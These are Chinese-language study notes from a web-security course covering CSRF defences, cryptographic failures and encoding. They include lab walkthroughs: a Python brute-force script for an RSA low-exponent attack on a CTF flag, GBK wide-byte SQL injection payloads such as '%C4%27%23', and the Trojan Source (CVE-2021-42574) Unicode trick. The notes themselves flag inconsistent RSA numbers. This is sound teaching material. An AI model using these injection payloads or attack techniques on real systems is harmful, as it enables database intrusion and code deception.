> CSRF 一般发生在跨域场景，但**这句话并不绝对**——对于**同域场景**发生的 CSRF 攻击，上述配置项**难以抵御**。
> 虽然同域场景对攻击者能力要求更高，但一旦问题发生，**root 权限级别的 RCE** 仍然非常恐怖（Webmin 是系统配置工具，运行权限极高）。

> [!note] 方法论：从开源代码学漏洞挖掘（原文 p49，"授人以渔"）
> 1. 分析一个漏洞时，**一定要分析清楚函数调用关系**——清晰了解输入是经过怎样的过程最终影响到输出的；
> 2. 有质量的漏洞，产品团队一般会在漏洞公布的第一时间修复，可以使用 **GitHub 的版本比对功能**，拿漏洞出现的版本与修复后版本进行源码比对；
> 3. 通过这种方式可以学习优秀项目如何解决同类安全问题，快速提升开发水平。

#### 防御方案（p49-p51）

###### 方案 1：同源策略（p49）

- **设计思路**：针对 CSRF 第一特征（跨域场景），**禁止外域（或不受信任的域名）对 Web Server 发起请求**；
- **判定依据**：HTTP 协议中的两个 Header 字段 —— **`Origin` Header** 和 **`Referer` Header**；
- **为什么可靠**：这两个字段**在浏览器发送请求时会自动携带，并且不能由前端修改**；
- **兜底策略**：必须承认浏览器种类多，较旧版本可能不支持该 Policy，**如果出现这种情况最好的策略就是阻止这次请求**。

> [!note] 留言补充：为什么还需要 Samesite Cookie（读者"孜孜"，p53-p54）
> "理论上，在现代浏览器下，CORS 完全可以防止 CSRF，因为永远可以校验 origin。**但是如果使用 img tag，浏览器就不会发送 origin header**（这是 HTML 设计的失误）"，于是服务端无法知道这是跨域请求，恶意网站监听 `img onload` 事件就能判断资源是否加载成功——可用于**判断用户是否登录某些网站、是否在企业内网**。
> 更严重者可利用 img 标签请求 JSON 数据并通过 **CPU 的 bug** 拿到该 JSON 数据。
> **这正是新增 Samesite Cookie 的原因**：让跨域请求无法默认携带 cookies，从而避免 CSRF。

###### 方案 2：CSRF Token（p49-p50）

**为什么需要**：同源策略在**本域发起的 CSRF** 场景下失效，因此需要更严格的防护。

**实现思路**：为**每一个 form 表单生成唯一的 token**，并在 form 提交时验证 token；**token 需要保证不可预测**。

**两种客户端实现**：

| # | 方式 | 细节 |
|---|---|---|
| 1 | **服务端生成 + Session 存储** | 用户访问页面时由服务器生成 Token，存放于 **Session** 中；Token 生成一般通过**加密算法**实现，输入一般包括**随机字符串、时间戳**；**Token 也有有效期** |
| 2 | **页面加载时 JS 遍历 DOM 插入** | 每次加载页面时通过 JS 遍历 DOM 树结构插入 Token |

**服务端验证（分布式场景的重点）**：

```text
GET: http://example.com?csrf_token=value
POST: <input type = "hidden" name = "csrf_token" value = "value"/>
```

| 方案 | 做法 | 优点 |
|---|---|---|
| **中间件存储** | 将 Token 存储在 **Redis** 等中间件上 | 保证不同服务器取得的 token 值一致 |
| **动态计算** | Token 原始输入不再采用随机数，而是采用 **UID 等用户信息**；加密算法采用**对称加密** | 任何一台分布式服务器取到 Token 后都可解密并比对正确性，无需共享存储 |

> [!warning] 易错点：Session 存 Token 在分布式下的问题
> 原文明确："对于分布式 Web 应用，使用 Session 存储 Token 会非常不方便"。
> 解决路径只有两条：**集中存储（Redis）** 或 **无状态化（对称加密动态计算）**。

###### 方案 3：接口设计层保护（p50）

- **例外处理**：用户来自**搜索引擎链接的跳转**会被无差异判定为 CSRF 攻击，因此需要判断特定情况并放行；**一般情况下我们都会放行 GET 请求**；
- **由此产生的设计约束**：**不要在 GET 请求中允许用户执行敏感操作**（否则放行了 GET 就等于放行了攻击）；
- **"人工形态的 CSRF_Token"**：在许多重要的**支付环节**，最后一步需要发送手机验证码、邮件验证码或进行人脸识别——这是通过**应用流程设计**实现的 CSRF_Token 变种验证。

> [!note] 关键结论：XSS 是 CSRF 防御的"天敌"
> 原文 p50-p51：现在的防御方案主要考虑如何防止**跨域** CSRF，因为攻击者无法获取 Token，所以普遍认为本域 CSRF 暂时安全。
> **但如果 XSS 和 CSRF 问题同时在本域发生，由于 XSS 可以让攻击者获取 Token，CSRF 的防御就宣告失效。**
> → 因此需要在设计和开发中**严格过滤用户输入**，确保用户不能输入不希望出现的内容，这样可以**同时规避 XSS 和 CSRF**（见 **XSS**）。

###### 方案 4：双重 Cookie（p50-p51）

**思路**：当用户访问 Web 网站时，Web 应用为用户**随机生成一个新的 Cookie 值**；每次执行表单提交操作时都需要携带这个 Cookie 值。由于**同源策略**的保护，攻击者无法获取或修改这个 Cookie 项，从而实现 CSRF 防护。

| 优点 | 局限 / 风险 |
|---|---|
| 无需为每个表单新增 Token 机制，"通过现有的组件"实现 | 需要用到 **JavaScript**，在 **JavaScript Disabled** 的浏览器中无法工作 |
| 实现简单 | 若本域存在 **XSS** 漏洞，该防御失效 |
| | 为确保 Cookie 传输安全，需要**整站 HTTPS**，否则 Cookie 泄露也会导致防御失效 |

#### 总结与思考题（p51-p52）

**CSRF 三大特征回顾**：① 攻击一般发生在跨域场景下（外域更容易被攻击者控制）；② CSRF 攻击过程中**并没有获取到用户的登录凭据**，只是借用户之手发送恶意请求；③ 攻击者可采用图片 URL、超链接、表单提交等许多方式。

**四种防御方案回顾**：同源策略、**CSRF Token**、接口设计层保护、**双重 Cookie**（以及留作作业的 **Samesite Cookie**）。

> [!question] 思考题（原文）
> 为了防御 CSRF，除了上述安全方案，业内提出了一种新的解决方案——**Samesite Cookie**，你可以通过自己的研究，讲讲它和双重 Cookie 的区别吗？

> [!note] 留言精华：Samesite Cookie 详解（读者 DoHer4S，作者称赞，p52-p53）
> **三种取值**：
>
> | 取值 | 行为 | 备注 |
> |---|---|---|
> | `Lax` | Cookies 允许和**顶级导航**一起发送（即跨域请求），支持三种情况：**链接、预加载请求、GET 表单** | 支持第三方搜索引擎的 GET 请求 |
> | `Strict` | Cookies 只会在**第一方上下文**发送，不会与第三方网站发起的请求一起发送；**只有当前网页 URL 与请求目标一致才带上 Cookie** | 举例：同时登录 QQ（Lax）和 Github（Strict）后从外链跳转，Github 会要求重新登录 |
> | `None` | 不对 Cookies 做任何限制 | **非常不安全，无法防范 CSRF** |
>
> **与双重 Cookie 的根本区别**：
> - **Samesite Cookie** 限制的是 **Cookie 的使用范围**——作用是阻止第三方滥用 Cookie（即"向某 URL 发送请求能否携带 Cookie"）；
> - **双重 Cookie** 是：用户访问页面（特定域名）时**注入一个 Cookie，该 Cookie 由前端随机生成**（非后端决定），提交给后端存储；前端重新请求时再把该 Cookie 通过 **URL 参数**发回，后端比对是否与第一次访问相同，相同则放行。
>
> **各自缺点**：
> - **Samesite**：① 网站有多个子域时，主域 Cookie 无法被携带到子域；② `Lax` 下仍存在 CSRF 可能性，设为 `Strict` 又影响用户体验。
> - **双重 Cookie**：① 占用 Cookie 与 URL 的额外空间；② 若 XSS 获取到客户端 Cookie 则失效；③ **无法做到子域隔离**。

---

## 第二篇 密码学与随机性（讲 06-11，p52-p138）

> [!abstract] 本篇主线
> 这一篇对应 **OWASP Top 10 2021 排名第二**的风险类别：**A02 Cryptographic Failures（加密失败）**。
> 作者的定位很清晰：加密失败"**更多地体现为一种单点技术问题**，通常是由于开发人员对加密过程使用不合理造成的"。
>
> 六讲分别拆解六个"用错了"的点：
> - 讲 06：**用错了对象**——把编码当加密、把"流程性加密"当强度（**RSA** 低加密指数攻击）；
> - 讲 07：**用错了语言**——**弱编码**，程序之间的沟通语言本身不安全；
> - 讲 08：**用错了信任**——**数字证书**，攻击者能否伪造证书；
> - 讲 09：**用错了算法**——密码算法背后的数学问题如何影响代码可靠性；
> - 讲 10：**用错了随机源**——**弱随机数生成器**，随机数是否可预测；
> - 讲 11：**漏了步骤**——忘记加"盐"，加密结果强度不够。
>
> 一句话贯穿：**"只验证加密结果的正确性，却不验证加密结果的质量是不行的。"**

---

### 06 加密失败：使用了加密算法也会被破解吗？（p52）

> [!tip] 本讲定位
> 开场故事极有记忆点：作者的 i7-4790k 台式机（16GB 内存 + 256GB SSD）风冷 70℃，换水冷后**开机 99℃、不到 20 分钟自动关机**；折腾半天发现**螺丝没拧紧导致接触不严密**。
> **寓意**：面对一个完全不了解的**黑盒产品**，出问题的可能性很大——加密函数正是这样一个黑盒。

#### 加密失败的整体图景（p56-p57）

**加密的本质**："加密是一个数学问题，应用到了开发场景。加密函数就像一个黑盒，开发人员能够考虑的只有输入和输出，其中输出还是非常复杂的。"

> [!warning] 核心命题（本讲最重要的一句话）
> **"只验证加密结果的正确性，却不验证加密结果的质量是不行的。"**
> 接下来的几讲（07-11）重点讨论的正是**加密结果的质量问题**。

**加密渗透的场景（原文列举，p56）**：数据安全首先要考虑**传输层**和**存储层**的安全，这些环节主要采用加密保护。

**六条自查清单（p56，可直接当 checklist 用）**：

| # | 自查项 |
|---|---|
| 1 | 目前数据是否是通过**明文**进行传输的？ |
| 2 | 目前业务系统中是否存在**旧版本或者强度比较低的加密函数**？ |
| 3 | 服务器上的**证书是否合法有效，证书信任链是否完整**？ |
| 4 | 加密函数的**初始化序列**是否被合理使用？是否使用了不安全的加密操作，比如 **ECB**？ |
| 5 | **随机数**是否得到了合理的初始化，以及是否使用了**硬编码种子**？ |
| 6 | 加密错误信息或者**侧信道信息**是否导致密码可破解？ |

#### 五类典型攻击场景（p56-p57）

| # | 场景 | 原理与后果 |
|---|---|---|
| 1 | **数据库加密** | 以 MySQL 为例，数据库可通过**内部加密函数**实现数据加密存储；然而在数据读取过程中由于经过**自动解密**过程，**SQL 注入**这样的攻击就有可能获取到数据库中的**明文** |
| 2 | **数据明文传输** | 企业内网许多系统**并未强制要求 TLS**；攻击者一旦穿越边界（脆弱的边界路由设备 / 有漏洞的无线网络设备 / **鱼叉式网络钓鱼**），便可通过**嗅探、ARP 欺骗**等方式窃取网络数据（含登录凭据），进而在内网横向移动 |
| 3 | **加密强度不够** | 开发者"走流程"地进行了加密操作，但强度不足以抵御破解 |
| 4 | **弱 HASH** | 见下方三种攻击分类 |
| 5 | **签名验证不当** | 通信协议中数据段会涉及签名以保证**完整性和不可篡改**；实际问题包括：① **签名未认证**；② **仅验证签名的有效性，但没有重新从数据段计算签名进行比对**——都可能导致攻击者绕过 |

###### 弱 HASH 的三种攻击（p57，高频考点）

| 攻击 | 能力描述 |
|---|---|
| **原像攻击（preimage attack）** | HASH 算法因设计缺陷不能满足安全性需求，导致攻击者能够**判断出原始输入** |
| **第二原像攻击（2nd preimage attack）** | 攻击者能够找到**其他输入**，并且生成**同样的 HASH 输出** |
| **生日攻击（birthday attack）** | 攻击者能够找到**多个输入**，并且生成**同样的 HASH 输出** |

> [!warning] 辨析：第二原像 vs 生日攻击
> - **第二原像**：给定固定的 $x$，找到 $x' \ne x$ 使 $H(x')=H(x)$（**有目标**）；
> - **生日攻击**：不预设目标，只要找到**任意一对碰撞** $H(x_1)=H(x_2)$ 即可（**无目标**，复杂度约 $2^{n/2}$）。
> 原文对两者的区分正是"给定一个输入 / 找到多个输入"。

#### 案例实战：RSA - 低加密指数攻击（p57-p62）

###### RSA 算法基础（p58）

- 地位：**目前应用最广泛的非对称加密算法之一**
- 变量定义：`plain_text` = 明文，`cipher_text` = 密文，`(n,e)` = 公钥，`(n,d)` = 私钥
- 加密过程：$plain\\_text^{\ e} \equiv cipher\\_text \pmod n$
- 解密过程：$cipher\\_text^{\ d} \equiv plain\\_text \pmod n$

**攻击者的已知条件**：① 密文 `cipher_text`；② 公钥 `(n,e)`。
**任务**：根据已知条件获取明文 `plain_text`。

###### 漏洞挖掘的两条黄金法则（p58，本讲最值钱的方法论）

> [!note] 黄金法则（适用于 Web 系统、二进制应用、区块链系统或其他程序漏洞）
> 1. **判断漏洞是否存在** —— 需要你**熟悉目标系统的开发与设计过程，深刻理解特定功能的最佳实践**。
>    （对低加密指数攻击而言：**不理解 RSA 算法加密过程，就无法判断漏洞是否存在**）
> 2. **降低攻击向量空间** —— 要求你**足够了解目标系统的执行逻辑**，在此基础上有目的地**缩小测试范围**。
>    （对低加密指数攻击而言：**执行数学变换进行判断**的过程，就是在有效地缩小测试范围）
>
> 这两条适用于许多漏洞挖掘场景，**是本讲最需要背下来的内容**。

###### RSA 算法工作过程（p58-p59，手算示例）

场景：数学家小明要加密信息发给历史学家小密，买不起电脑，**手动计算** RSA 参数。

| 步骤 | 操作 | 数值 |
|---|---|---|
| 第一步 | 随机选择两个**不相等质数** p1、p2 | `p1 = 23`，`p2 = 71`（实际应用中 p1、p2 越大，破解难度越高） |
| 第二步 | 计算 p1 × p2，得到第一个关键参数 **n** | `n = p1 x p2 = 1633`；**n 转换为 2 进制的长度 = 通常意义上描述的密钥长度** |
| 第三步 | 计算 **φ(n)**，在 1~φ(n) 间随机选取一个与 φ(n) **互质**的整数，得到 **e** | `φ(n) = (p1-1) x (p2-1) = 1540`，`e = 19` |
| 第四步 | 通过**模逆元**计算 **d**，需满足 `e x d ≡ 1 (mod φ(n))` | — |
| 收尾 | **销毁 p1、p2**，自己留存 `(n,d)` 私钥，将 `(n,e)` 公钥发给对方 | — |

**RSA 安全性分析（p59，三步推理）**：

1. 公钥信息是公开的 → 可认为 **n 和 e 是已知的**；问题变成：已知 n 与 e 能否推导出 d？
2. 根据第四步，**e 与 φ(n) 是计算出 d 的前提**（e 已知）；根据第三步，**p1 与 p2 是计算出 φ(n) 的前提**，而 `n = p1 x p2`；
3. 因此**私钥安全性就依赖于 n 因数分解的难度**。目前数学界对于**大整数因数分解**并没有很好的解决方案，因此 RSA 的安全性得以保证。

> [!note] 关键点
> RSA 的安全性**不是**"大整数分解被证明不可解"，而是"**目前**数学界没有很好的解决方案"。这是一个**计算复杂性假设**，而非数学证明。

###### 实战过程（p59-p62）

**环境**：登录谜团（`mituan.zone`）并选择 **【RSA - 低加密指数攻击】** 环境，启动后可在 home 目录找到两个文件：

```bash
total 16
-rw-rw-r--@ 1 hunter  staff  512  6  2  2019 flag.enc
-rw-rw-r--@ 1 hunter  staff  796  6  2  2019 pubkey.pem
```

**第一步：解析公钥**

```bash
openssl rsa -pubin -text -modulus -in pubkey.pem
Public-Key: (4096 bit)
...
Exponent: 3 (0x3)
Modulus=B0BEE5E3E9...
...
```

其中 **n = Modulus**、**e = Exponent**。

**第二步：数学变换**

```text
plain_text ^ e ≡ cipher_text (mod n)
其中e、n、cipher_text均是已知的，进行一下简单的格式变换可以得出
plain_text = (kn + (cipher_text mod n)) ^ 1/3
```

**原理**：当 `e = 3` 且明文较短时，可能存在某个整数 `k` 使得 $c + kn$ 恰好是一个**完全三次方数**，此时直接开三次方即可得到明文——**这就是"低加密指数"可被暴力破解的原因**。

**第三步：暴力破解代码（Python，原样保留）**

```python
import os, time
import gmpy2
def main():
   start_time = 0
   c_time = 0
   n = 72105952757214595949786607065724474654081829873524172138243589276727935
   k = 0
   c_path = os.getcwd()
   fname = c_path + "/flag.enc"
   print(fname)
   f = open(fname, 'rb')
   c = f.read()
   c_num = int.from_bytes(c, byteorder='big')
   mod_num = c_num % n
   print('n = ' + str(n))
   print('mod = ' + str(mod_num))
   start_time = int(time.time())
   while True:
       c_time = int(time.time())
       time_pass = c_time-start_time
       if (c_time - start_time) == 10:
           print("current k: " + str(k))
           start_time = c_time
       y = k * n + mod_num
       root_num, status = gmpy2.iroot(y,3)
       if status == 1:
           break
       else:
           k = k + 1
   print('plain_text = ' + str(root_num))
if __name__ == "__main__":
   main()
```

**要点**：
- 依赖 `gmpy2.iroot(y, 3)` 做**整数开三次方**，返回 `(root, status)`，`status == 1` 表示**恰好整除**（完全三次方数）；
- 循环递增 `k`，等价于在"候选明文空间"里枚举；
- 每 10 秒打印一次当前 `k`，便于观察进度。
- **运行时间：约 300s**

**第四步：得到明文数值并转字符**

```text
plain_text = 440721643740967258786371951429849843897639673893942371730874939742
```

```python
def main():
   plain_text = 44072164374096725878637195142984984389763967389394237173087493
   plain_text_in_char = []
   while plain_text != 0:
       plain_text, c = divmod(plain_text, 256)
       plain_text_in_char.append(chr(c))
   plain_text_in_char.reverse()
   print(''.join(plain_text_in_char))
if __name__ == "__main__":
   main()
```

**最终输出（flag）**：

```text
Didn't you know RSA padding is really important? Now you see a non-padding mess
```

> [!warning] 原文数值不一致（显式标注，不代为圆场）
> 1. `openssl` 解析结果显示 `Public-Key: (4096 bit)`，但破解代码中 `n = 72105952757214595949786607065724474654081829873524172138243589276727935...`（约 71 位十进制，且原文此处**被截断**），与 4096 bit（约 1233 位十进制）**明显不匹配**；
> 2. 输出 `plain_text` 的两处数值也不一致（一处以 `...874939742` 结尾，另一处以 `...087493` 结尾且被截断）。
> **原文此处存在数值/排版不一致，如实标注。** 原理与代码逻辑不受影响。

> [!note] 关键结论：为什么能破解成功（p62）
> 原文补充的重要知识点：**RSA 属于块加密算法**，与之对应的是**流加密**。块加密是**有 padding 机制**的。
> **能够破解成功的另一个主要原因是明文并没有采用 padding 来补齐块长度**——如果明文长度足够长，就会使得**暴力破解所需时间快速攀升**，进而更有效地抵御攻击。
> → 这与最终 flag 的文案（"RSA padding is really important"）完全呼应。

#### 防御建议（p62-p63，五个层面）

| 层面 | 建议 |
|---|---|
| **数据层面** | 对数据进行**分类分级**，识别出需要重点保护的数据类型；**不要存储不使用的敏感数据**——**不被存储的数据是不可能丢失的** |
| **存储层面** | 关闭可能包含敏感数据的**缓存功能**；确保所有敏感数据在**静态存储**中都以**加密形态**存放 |
| **传输层面** | 确保所有数据传输协议都启用安全功能，比如 **TLS**；不要使用传统的不安全协议传输敏感数据，如 **FTP、SMTP** 等 |
| **算法层面** | 使用**标准的加密算法**，保证算法及时更新，合理管理密钥；**不要使用已经被验证安全性不足的算法，如 MD5、SHA1、PKCS 1 v1.5 等** |
| **随机化层面** | 密钥需使用**密码学算法随机生成**；若使用口令密码，需通过**口令密码生成函数**产生最终密钥；除密钥外，还要确保密码算法中**涉及参数的随机化生成**，确保无法被预测 |

> [!warning] 高频考点：被点名的不安全算法
> **MD5、SHA1、PKCS 1 v1.5** —— 这三个是原文明确列举的"已被验证安全性不足"的算法。
> 另外第 4 条自查项还点名了 **ECB**（不安全的加密操作模式）。

#### 总结与思考题（p62-p63）

**本讲回顾**：① 探讨了产品开发中涉及加密算法的常见问题并列举典型攻击场景；② 通过 RSA 低加密指数攻击案例学习 RSA 原理，并成功攻击一段 RSA 加密结果。

**结论**：即使是全球闻名的 RSA 算法，**如果使用方式不当，也存在被破解的可能性**。

> [!question] 思考题（原文）
> 这节课程中我们所编写的低加密指数攻击代码，仍然有进一步优化的空间，你可以提高这段攻击代码的执行效率吗？
>
> 笔记补充思路：当前的 `k` 是**逐个 +1 线性枚举**且每次都调用大整数开方（成本高）。优化方向包括缩小 `k` 的搜索上界（由明文长度上限推导）、用二分/数学性质直接定位 `k`、或改用更快的整数开方实现。

> [!info] 建议复习原书图表：第 59 页 - RSA 参数推导流程图（p1×p2 → n → φ(n) → e → d）
> 一句话概括：该图把 RSA 密钥生成拆成"选质数 → 算 n → 算 φ(n) → 选 e → 模逆求 d → 销毁 p1/p2"六步；
> 核心结论是**私钥安全性的唯一支点是大整数分解的难度**，任何让"模 n 的代数结构退化"的用法（如小 e + 短明文 + 无 padding）都会绕过这个支点。

---

### 07 弱编码：程序之间的沟通语言安全吗？（p64）

> [!tip] 本讲定位
> 开场隐喻：双十一购物——电商平台无法为每种商品打造一条运输线路，于是**用方形硬纸盒统一封装**。
> **编码 = 把数据封装成传输协议支持的形态**。
> 一句话记住本讲的核心警告：**"编码是不具备保密性的。就像快递小哥只是不想知道包装里面是什么东西，如果他想知道的话，应该是一件不难的事情。"**

#### 什么是编码（p64-p65）

- **维基百科定义**：编码是**信息从一种形式或格式转换为另一种形式**的过程；解码则是编码的逆过程。
- **为什么需要编码**：在服务端与客户端传输数据的过程中，我们**无法确认传输的内容中是否包含传输协议不支持的内容**，因此在数据传输之前希望通过编码的方式将传输数据**规范化**。

> [!warning] 高频考点：编码 ≠ 加密
> 编码**只解决"能不能传"**，不解决"被不被看"。
> 把敏感数据做 Base64 后再传输/存储，等于**明文**。

#### 字符编码体系（p65）

**字符编码**定义：把**字符集中的字符映射为指定集合中的某一个对象**，以便文本在计算机中存储或在网络之间传递。

**字符集谱系（原文列举，p65）**：

| 类别 | 代表字符集 |
|---|---|
| 早期标准 | `ASCII`、`EBCDIC` |
| 西欧标准 | `ISO-8859-1`、`ISO-8859-5`、`ISO-8859-6`、`ISO-8859-7`、`ISO-8859-11`、`ISO-8859-15` |
| DOS 字符集 | `CP437`、`CP737`、`CP850` |
| Windows 字符集 | `Windows-1250`、`Windows-1251`、`Windows-1252` |
| 中文 | `GB2312`、`GBK` |
| Unicode | `Unicode`、`UTF-7`、`UTF-8`、`UTF-16`、`UTF-32` |

###### ASCII（p66）

- 全称 `American Standard Code for Information Interchange`（美国信息交换标准代码）
- **一个字符占 8 位（bit）**，第一位**总是 0** → 支持 $2^7 = 128$ 个字符
- 其中 **`00100000`~`01111110`** 之间都是**可打印字符**
- 查看命令（Mac/Linux）：`man ascii`

```text
> man ascii
ASCII(7)             BSD Miscellaneous Information Manual             ASCII(7)
NAME
    ascii -- octal, hexadecimal and decimal ASCII character sets
DESCRIPTION
    The octal set:
    000 nul  001 soh  002 stx  003 etx  004 eot  005 enq  006 ack  007 bel
    010 bs   011 ht   012 nl   013 vt   014 np   015 cr   016 so   017 si
    020 dle  021 dc1  022 dc2  023 dc3  024 dc4  025 nak  026 syn  027 etb
    030 can  031 em   032 sub  033 esc  034 fs   035 gs   036 rs   037 us
    040 sp   041  !   042  "   043  #   044  $   045  %   046  &   047  '
    050  (   051  )   052  *   053  +   054  ,   055  -   056  .   057  /
    060  0   061  1   062  2   063  3   064  4   065  5   066  6   067  7
...
```

###### GB2312 & GBK（p66-p67）

**GB2312 的三个特征**：
1. 使用**两个 8 位**来进行编码；
2. **0～127** 编号的字符使用 ASCII 标准编码；
3. 两个**大于 127** 的字符连在一起时表示一个汉字，前一个称为**高字节**，后一个称为**低字节**。

**全角 / 半角**：通常所说的**全角字符就是双字节字符**，而**单字节字符就是半角字符**。

**GBK 的优化（K = "扩展"）**：第 3 条被优化为——**允许低字节使用 0~127 的字符，仅凭借高字节判断是否为中文**。

> [!warning] 这个"优化"正是宽字节注入的技术前提
> 低字节允许落回 ASCII 范围（含 `\` = `0x5C`），才使得"高字节 + 反斜杠"能被 GBK 解释为一个合法汉字。

**编码示例（原文原样）**：

```text
你好hello123
\xC4\xE3\xBA\xC3\x68\x65\x6C\x6C\x6F\x31\x32\x33
```

###### Unicode & UTF-8（p67）

- **Unicode**：ISO 提出的囊括全球所有文字的终极解决方案。最初规定所有字符用**两个字节**表示（**UTF-16**）；后发现不够用，扩展到**四个字节**（**UTF-32**）。最新 Unicode 已支持 **emoji**
- **存储成本问题**：ASCII 单字符 1 字节，GBK 仅 2 字节，全部用 UTF-32 表示**至少 2 倍存储空间膨胀**
- **UTF-8**：一种**变长编码**——对 ASCII 码用 1 个字节表示，面对其他类型的编码就在**前面加一个高位字节**。因此在"普遍英文 coding 但携带中文注释"的环境中非常适合

**编码示例对比（原文原样）**：

```text
# Unicode 编码示例
你好hello123
\x00004F60\x0000597D\x00000068\x00000065\x0000006C\x0000006C\x0000006F\x0000003
```

```text
# UTF-8 编码示例
你好hello123
\xE4BDA0\xE5A5BD\x68\x65\x6C\x6C\x6F\x31\x32\x33
```

> [!warning] 原文笔误
> 第 68 页小标题原文写作 "**TF-8 编码示例**"（缺 `U`），正文与表格中均为 `UTF-8`。**原文此处笔误，如实标注。**

#### 程序编码（p68）

###### URL 编码（百分号编码）

- 又称**百分号编码**，编码特征**以 `%` 开头**，主要用于 URL 的编码，也适用于 URI
- **URI 允许的字符分两类**：
  - **保留字符**：具有特殊含义的字符，如 `! * &` 等；
  - **未保留字符**：不具备特殊含义的字符，如 `A B C` 等。
- **规则**：如果一个保留字符在上下文中是有意义的，并且需要在 URI 中按内容格式展示，就要使用百分号编码。百分号编码**首先把字符的 ASCII 值表示为两个 16 进制数字，然后在其前面放置转义字符 `%`**；**对于非 ASCII 字符则先转换为 UTF-8 字节序，然后再放置转义字符 `%`**

```text
你好hello123
%E4%BD%A0%E5%A5%BDhello123
```

###### Base64 编码（p69）

- 用 **64 个字符**来表示二进制数据的方法
- $64 = 2^6$ → **每 6 位可映射到一个可打印字符**；每 6 位等于**四分之三字节** → 可计算**编码膨胀率**（约 4/3）
- 通常用于表示、传输以及存储二进制数据
- **补齐规则**：若要编码的字节数**不能被 3 整除**，先使用 "0" 将不足的字节数在末尾补足使其能被 3 整除，再进行编码；**增加的字节数在末尾用等同数量的 `=` 进行标记**

```text
你好hello123
5L2g5aW9aGVsbG8xMjM=
```

> [!note] 识别特征（原文 p74 总结）
> - **URL 编码**：结果**以 `%` 开头**，编码结果与 GBK / UTF-8 的原始编码非常相似；
> - **Base64**：结果**均为可打印字符**，且**末尾可能存在 `=` 符号**，主要适用场景是二进制数据传递；其他 Base 编码（Base32 等）也有相似之处。

#### 编码 vs 加密 vs 转义（p69-p70）

###### 编码 v.s. 加密（p69）

| 相同点 | 不同点 |
|---|---|
| **编码与加密都是可逆运算** —— 对编码数据解码可恢复原始数据；对加密数据解密同样可获得原始数据 | **编码只需要 1 个输入**（待编码数据），而**加密需要 2 个输入**（待加密数据 + 加密密钥） |
| | **编码的目的是方便数据交互（可用性）**；**加密的目的是保护数据交互（机密性）** |

###### 编码 v.s. 转义（p69-p70）

**为什么容易混淆**：与加密相比，转义同时具备"**只需要一个输入**"与"**可逆运算**"两个条件。

**区分方法——看"目的"**。**转义通常有两个目的**：
1. **编码一个语句上的实体**，比如设备命令或者无法被打印字符直接表示的特殊数据；
2. **作为特殊字符引用**，主要用于表示无法在当前上下文中以可打印形态录入的字符，比如回车符。

**形式特征**：转义字符开头的字符序列被叫做**转义序列**；通常一个转义字符**并没有它自己的意思**，因此转义序列一般具有 **2 个或更多字符**。

#### 案例实战（p70-p73）

> [!info] 靶场
> 原文说明：以下实战案例已搭建在 **MiTuan**，搜索 **【编码漏洞合集】** 即可直接使用。

###### 案例 1：宽字节注入（p70-p72）

**环境**：启动靶机后可直接看到一个支持 **HTTP GET** 请求的页面，页面**告诉了我们该示例漏洞内部的代码逻辑**——程序内部通过 **`addslashes`** 函数对用户 GET 请求中的 `str` 参数进行处理，然后拼接到 SQL 语句中；同时页面上**将打印实际执行的 SQL 语句**，方便调试。

**第一步：寻找注入点**
页面仅支持 `str` 一个参数，因此注入点就在这里。尝试常规注入方式：

- 输入 `1` 和 `1'`，发现经过 `addslashes` 处理后 **SQL 语句并没有被闭合**，无法执行注入：

```sql
select * from user where user='1\''
```

**关键启发**：从这个完整 SQL 语句可以发现 **`1` 与 `\` 是连续字符**——如果将 `1` 修改为特殊字符，使其能通过**编码组合与 `\` 组成新的字符**，就能实现编码绕过。

**第二步：找出能与 `\` 组成新字符的特殊字符**
- 通过编码工具得知 **`\` 的 GBK 编码是 `\x5C`**；
- GBK 中汉字编码的特征已知，只需选取一个合适的**高位字节**；
- 作者选择 **`\xC4`**，通过编码工具可得 **`\xC4\x5C` 是汉字"腬"**；
- 拼接完成后的完整内容为 `\xC4\x5C\x26\x23\x33\x39\x3B`（即"腬" + `&#39;`）。

**第三步：构造参数**
GET 请求中的 `str` 参数需应用 **URL 编码格式**，而**得到 GB2312 的 URL 编码只需在前面增加 `%` 符号**。因此将 `%C4` 与 `'` 拼接，得到完整参数 **`%C4%27`**。

**效果**：

```sql
select * from user where user='腬''
```

**进一步注入**，追加其他 SQL 控制字符：

```text
str=%C4%27%23
select * from user where user='腬'#'
```

> [!note] 宽字节注入的完整成因链（本讲最重要结论）
> 1. `addslashes()` 在 `'` 前插入 `\`（`\x5C`）；
> 2. 客户端连接数据库时使用的字符集是 **GBK/GB2312**（双字节）；
> 3. 攻击者在高位补一个 `\xC4`，使 `\xC4\x5C` 被**整体解释为一个汉字**；
> 4. 反斜杠被"吃掉"，`'` 重新成为**有效的 SQL 闭合符**。
> 原文定性：其发生的**根源在于数据与命令的结合**，但**直接导火索是字符处理函数考虑不全**，对于**编码转换场景未经过严密处理**，产生了编码绕过的后果。
> 修复：统一使用 `UTF-8`（`set names utf8`）或对连接字符集做严格约束，使用预编译（参数化查询）。

###### 案例 2：CVE-2021-42574（p72-p73）

| 属性 | 值 |
|---|---|
| CVE | `CVE-2021-42574` |
| 发现者 | **剑桥大学**的研究人员 |
| 成因 | **编码问题**引起 |
| 常见场景 | 常见于**供应链污染**类型漏洞 |

**表面代码**（看起来 `isAdmin = false`，应直接进入 `return`，不产生任何输出）：

```c
#include <stdio.h>
#include <stdbool.h>
int main() {
   bool isAdmin = false;
   /* begin admins only */ if (isAdmin) {
       printf("You are an admin.\n");
   /* end admins only */ }
   return 0;
}
```

**实际运行结果（反直觉）**：

```bash
$> clang program.c && ./a.out
You are an admin.
```

**尽管 `isAdmin` 的值为 `False`，程序仍然执行了 `if` 判断分支内部的函数！**

**真实代码**（把控制字符显式写出来后）：

```c
#include <stdio.h>
#include <stdbool.h>
int main() {
   bool isAdmin = false;
   /*RLO } LRIif (isAdmin)PDI LRI begin admins only */
       printf("You are an admin.\n");
   /* end admins only RLO { LRI*/
   return 0;
}
```

**原理**：奥秘在"**控制字符**"上。通过使用 **Unicode 控制字符**，可以将编码的顺序进行**视觉效果上的反转**。在真实代码中，**`if` 语句完全被注释符号包裹，根本不存在真实判断逻辑**——读者在 IDE 里看到的"正常代码"与编译器看到的实际代码完全不同。

**涉及的 Unicode 控制字符**：`RLO`（Right-to-Left Override）、`LRI`（Left-to-Right Isolate）、`PDI`（Pop Directional Isolate）。

> [!note] 为什么 Unicode 要设计这些字符（原文澄清）
> **并非 Unicode 有恶意。** Unicode 诞生的目的是囊括全球文字——既有像汉字这样**从左到右**读写的文字，也有像阿拉伯语这样**从右到左**读写的文字。为了满足这种文字应用场景，**Unicode 提供了影响阅读顺序的控制字符**。
> 这些字符被滥用于攻击，是"合法特性被用于恶意目的"的典型。

